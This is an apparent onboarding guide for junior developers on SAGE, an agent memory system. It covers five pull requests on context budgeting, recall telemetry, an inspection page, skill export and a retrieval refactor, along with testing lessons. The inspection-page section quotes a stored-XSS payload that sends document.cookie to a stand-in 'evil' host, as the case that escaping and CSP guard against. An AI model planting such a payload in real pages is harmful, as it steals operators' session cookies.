# R7 Full Guide — Junior Developer

> **Checklist:** [`JUNIOR_DEV_TASKS_R7.md`](JUNIOR_DEV_TASKS_R7.md)
> **Origin:** [`reviews/tencent_agent_memory_comparison.md`](../../reviews/tencent_agent_memory_comparison.md)

This guide assumes you have never touched SAGE. By the end you should be able to rebuild any
of the five R7 code changes from scratch and debug them when they break.

---

## 0. The mental model you need first

SAGE stores memory in **four layers**, most-distilled first. Everything in R7 makes sense only
once this is in your head:

```
L3  profile doc    one paragraph about the user      profiles.profile_doc
     ↑ written by the consolidation worker every ~50 records
L2  topic tracks   evolving narratives per topic     topic_tracks
     ↑ written by the worker every ~20 records
L1  facts          typed records with provenance     facts + fact_embeddings_384
     ↑ extracted by the worker from paired turns
L0  messages       raw conversation                  conversations + messages
     ↑ written by the agent, every turn
```

Two processes touch this:

- **`src/sage_mcp_server.py`** — the HTTP API. Agents write L0 and read everything.
- **`src/sage_consolidate.py`** — the worker. Reads L0, writes L1, then rolls L1 up into L2/L3.

Three properties that explain most of the code:

1. **Nothing is deleted.** Reconciliation flips `facts.status` to `superseded` and sets
   `superseded_by`. Every automated decision is reversible and auditable.
2. **Tenants are separated by the database, not by code.** Every table has RLS; the app sets
   `app.current_profile_id` per transaction. If you write a query that bypasses
   `db_transaction()`, you have created a tenant leak.
3. **Stored memory is untrusted input.** It is model- and user-authored text. It gets
   displayed, embedded and returned — never executed, never interpolated unescaped.

---

## 1. R7-C1 — layered, budgeted `/memory/context` (PR #49)

### What was wrong

The endpoint returned facts + a hardcoded 20-message tail, uncapped. `content` allows 1 MiB,
so the worst case was ~20 MB. The only budget lived in the Python client
(`PREFETCH_TOTAL_BUDGET = 4000`), so any other caller got the unbounded version.

Separately, L2 and L3 were not in the response at all — clients made two more round trips.

### How to rebuild it

**Step 1 — a request model with defaults.** Subclass rather than extend `SearchRequest`, because
`/memory/search` shares that model and does not want these fields:

```python
class ContextRequest(SearchRequest):
    budget_chars: Annotated[int, Field(default=8000, ge=0, le=200_000)]
    include_layers: Annotated[list[str], Field(default_factory=lambda: list(CONTEXT_LAYERS))]
    recent_messages: Annotated[int, Field(default=20, ge=0, le=50)]
```

Every field defaulted ⇒ old request bodies still validate. That is what makes this additive.

**Step 2 — four pure helpers.** Keep the arithmetic out of the endpoint so it is testable
without a database:

| Function | Job |
|---|---|
| `_item_chars` | billable cost of one item (text fields only) |
| `_fit_items` | take items in order until the budget runs out; return `(kept, used, dropped)` |
| `_fit_text` | fit the single profile-doc blob, truncating with a marker |
| `_budget_report` | shape the `budget` block, omitting zero-drop layers |

**Step 3 — one transaction, four queries, then spend the budget in layer order.**

### The three decisions to understand

**Why messages yield first.** They are the only layer a caller can cheaply re-fetch
(`GET /conversations/{id}/messages`). Dropping the profile doc to save characters would remove
the one block the agent is guaranteed to need.

**Why whole items, not partial ones.** Half a fact reads as complete to the model but may have
lost its qualifier — "don't refactor the auth module" versus "don't refactor the auth module
*before the mobile cutover*". The truncated version is not less information; it is *wrong*
information.

**Why characters, not tokens.** The server has no tokenizer and must not load one
(`sentence-transformers` is already opt-in-only). Characters are a stable over-estimate.

### Debugging it

| Symptom | Cause | Check |
|---|---|---|
| `KeyError: 'budget'` in a client | server still on pre-#49 code | did the unit actually restart? |
| Agent lost its history | `budget.dropped.messages` non-zero | `grep "context budget exceeded"` |
| A layer is missing entirely | not in `include_layers` | absent ≠ dropped — see the response contract |
| 422 on a request that "looks fine" | typo'd layer name | the validator rejects unknown names deliberately |

---

## 2. R7-C2 — recall telemetry (PR #50)

### What was wrong

Retrieval quality was measurable only on demand, against a frozen golden set. A degrading HNSW
index, a client sending unnormalized embeddings, or a corpus outgrowing `top_k` were all
invisible — they look identical from outside: the agent starts answering as if it forgot things.

### How to rebuild it

One pure function computing scalars from the finished result list, one emitter, one parser.

```python
def _recall_signal(hits, floor=SAGE_RECALL_FLOOR) -> dict:
    # returned / usable / top / median / empty
```

Emitted **after the response is final**, so it cannot influence it:

```
recall endpoint=context hybrid=1 returned=5 usable=4 top=0.7912 median=0.5140 empty=0
```

### The two subtleties

**Keyword-only hits count as usable but carry no score.** An FTS hit arrives with
`distance: None`. It counts toward `usable` — an exact-term match is evidence regardless of
vector distance — but is excluded from `top`/`median`. Score it as `0.0` and every time hybrid
search works *well*, your metrics show a regression.

**`na` is not `0.0`.** `na` = no hit carried a score. `0.0` = a real, terrible score. Collapse
them and "hybrid found two exact matches" becomes indistinguishable from "the index returned
garbage".

### Why log lines and not a table

High-volume, low-value-per-row. An INSERT per retrieval buys SQL queryability that a stdlib
script already provides by parsing the stream. **Named ceiling: log retention.** The upgrade
path is a `retrieval_metrics` table with a policy in `schema/08_retention.sql` — the emitter is
one function and the parser is already separate.

### The trap to avoid

`TestRoundTrip` exists because the emitter and parser are in different files and must agree on
one format. Change the line format without changing the regex and **you get empty reports, not
an error** — a monitoring system that silently reports nothing is worse than none.

---

## 3. R7-C3 — inspection page (PR #51)

### What it is for

`/api/v1/stats` gives counts and bytes. The question that actually comes up is "why did the
agent recall that — or fail to?" Usually the answer is in the **supersede chain**: the fact is
still there, replaced by a worse LLM rewrite.

### Security — the part you must not get wrong

**Every value on this page is untrusted.** A fact whose text is
`<script>fetch('//evil/'+document.cookie)</script>` is a perfectly legal fact. Anyone who can
get text into memory — which is the entire *point* of a memory system — otherwise has stored
XSS against the operator's browser.

Three layers, none sufficient alone:

1. `_esc()` on **every** interpolated value. Not "except enums", not "except UUIDs" — those come
   from the database, and the database is what you are inspecting.
2. `Content-Security-Policy: default-src 'none'` — a miss in (1) still cannot load or exfiltrate.
3. No JavaScript in the page, so injected script has nothing to hide among.

**If you add a field to the page, add an escaping test in the same commit.**

Note the escaping tests assert the payload is **escaped, not dropped**. An operator debugging a
poisoned memory needs to see what it says.

### Why not a `?key=` query parameter

It would put the API key in browser history, the `Referer` header and every access log. Use
`curl` to a file, or an nginx location that injects the header and is `allow 127.0.0.1; deny all;`.

---

## 4. R7-C4 — skill export (PR #52) — **an experiment**

### Read this before touching it

The open question is **not** "can we generate skill files". It is "are the generated files any
good?" That is answerable in ten minutes with a dry run and unanswerable by argument.

**Closing this PR is a valid outcome.** "SAGE's instruction records are too fragmented to
project into skills without an LLM pass" is a genuinely useful finding.

### What it does

```
topic track + its instruction records  →  one <slug>.md Hermes skill
```

No LLM, no new table, no new dependency. A projection of data that already exists into a format
Hermes already loads.

### The real risk

Titles and record text are **model-authored and unconstrained**. A title containing a colon
produces a skill file Hermes *silently* fails to parse — and a silently unloaded skill is worse
than no skill, because nothing reports it.

`_yaml_quote()` escapes backslashes **then** quotes. Reverse that order and you double-escape
the backslashes the first step introduced. `_slug()` constrains filenames to `^[a-z0-9-]+$` —
`a/b`, `C:\path` and `..` are all legal titles and none may become a path.

---

## 5. R7-C5 — retrieval module (PR #53)

### What it is

A **move, not a rewrite**. Function bodies unchanged apart from expanded docstrings.

`sage_mcp_server.py` is ~1,530 lines and most of that is fine — a single-file FastAPI server is
a legitimate shape. Retrieval is the exception because it is the part that *keeps changing*.

### How to verify it really is a move

```bash
git diff main -- src/sage_mcp_server.py | grep '^+' | grep -v '^+++'
```

The only additions should be the import block. Everything else is deletion.

### The test that matters

`test_imports_without_any_env` spawns a fresh interpreter with every `SAGE_*` stripped. It runs
as a subprocess deliberately — import side effects happen once per process, so a monkeypatched
environment in a normal test body would prove nothing.

**If it fails, someone added module-level configuration to `sage_retrieval` and undid the reason
the module exists.**

---

## 6. How to run the tests

```powershell
$env:PYTHONPATH = "src"
python -m pytest tests -q
```

### Reading the skips

Tests split into two kinds:

- **Pure** — no database. These run everywhere and are what proves the logic.
- **Integration** — need `SAGE_TEST_DSN` *and* `SAGE_SCHEMA_DSN`, skip otherwise.

A skip is **not** a pass. `30 skipped` means thirty things are unverified on your machine.

### The fixture trap

`conftest.py`'s `client` fixture does **not** skip on its own — it boots the app, which opens a
DB pool, and errors. Only `auth_headers` carries the skip guard. So an integration test that
needs only `client` must still take `auth_headers`:

```python
def test_inspect_requires_auth(client, auth_headers):
    # auth_headers unused; it pulls in the skip guard
    assert client.get("/api/v1/inspect").status_code == 401
```

### Before merging anything

```bash
export SAGE_TEST_DSN="postgresql://sage_app:app@127.0.0.1:55432/sage_test"
export SAGE_SCHEMA_DSN="postgresql://postgres:postgres@127.0.0.1:55432/sage_test"
export SAGE_DSN="$SAGE_TEST_DSN" PYTHONPATH=src
python -m pytest tests -q
```

**`SAGE_TEST_DSN` must be the `sage_app` role, not the superuser.** Point it at `postgres` and
every grant-related test passes vacuously. That distinction is not pedantry — it is precisely
how R7-S1 stayed hidden through an entire phase of development.

All R7 branches have now been run this way and pass with zero skips. See
`JUNIOR_DEV_TASKS_R7.md` for the container setup and per-branch totals.

The `gate_*` shell tests remain unverified: `gate_05_pgaudit_e2e` needs pgaudit in
`shared_preload_libraries`, `gate_03_pitr_restore` needs WAL archiving, `gate_09_tls_validate`
needs the nginx front end. Run `tests/run_all_gates.py --require-live` on the deployment host.

### The lesson from R7-S1

A column-scoped `GRANT` looked correct in review and in every test, and was wrong in a way only
a real database could show:

```sql
GRANT SELECT (profile_doc, profile_doc_updated_at) ON profiles TO sage_app;
-- then, in the application:
SELECT profile_doc FROM profiles WHERE id = $1;
--                                     ^^ permission denied — id was never granted
```

PostgreSQL checks column privileges against **every column a statement references**, including
ones that never appear in the result. Three shipped code paths had been broken since Phase 3,
silently, because the client falls back to a cache and the worker logs and continues.

Two general lessons worth carrying:

1. **Test as the role that will run in production.** A superuser DSN would have passed all of it.
2. **A silent fallback hides the failure it was written to survive.** The client's
   "degrade gracefully on profile-doc failure" path is good engineering that also meant nobody
   noticed the endpoint had never once worked.

---

## 7. House style

Read a few existing functions before writing any. The conventions that are not obvious:

- **Docstrings explain *why*, not *what*.** `_fit_items` does not say "takes items until full";
  it says why partial items are worse than missing ones.
- **`ponytail:` comments mark deliberate shortcuts** and name the ceiling and the upgrade
  condition. `# ponytail: title-derived triggers; revisit only if a benchmark shows missed
  activations`. Harvest them with `/ponytail-debt`.
- **Flags are read per call, never captured at import**, so ops can flip them without a restart.
- **Issue IDs go in the code.** `(R3-S2)`, `(Fable review M-3)`, `(R7-C1)` — they let you find
  the review that motivated a line.
- **Every non-trivial change leaves one runnable check.** Preferably one that needs no database.

---

## 8. Where to look when something breaks

| Question | Place |
|---|---|
| Why does this endpoint behave this way? | `docs/TECHNICAL_SPECIFICATION.md` → API Reference |
| It forgot something it knew | `docs/OPERATIONS.md` → that exact runbook heading |
| Is retrieval degrading? | `scripts/report_recall.py` over `journalctl` |
| What does memory currently contain? | `GET /api/v1/inspect` |
| Why does this PR exist? | `docs/napmem/pr-r7-c*.md` |
| Why these five changes and not others? | `reviews/tencent_agent_memory_comparison.md` |
| How do I turn things on in production? | `docs/napmem/RUNBOOK.md` |
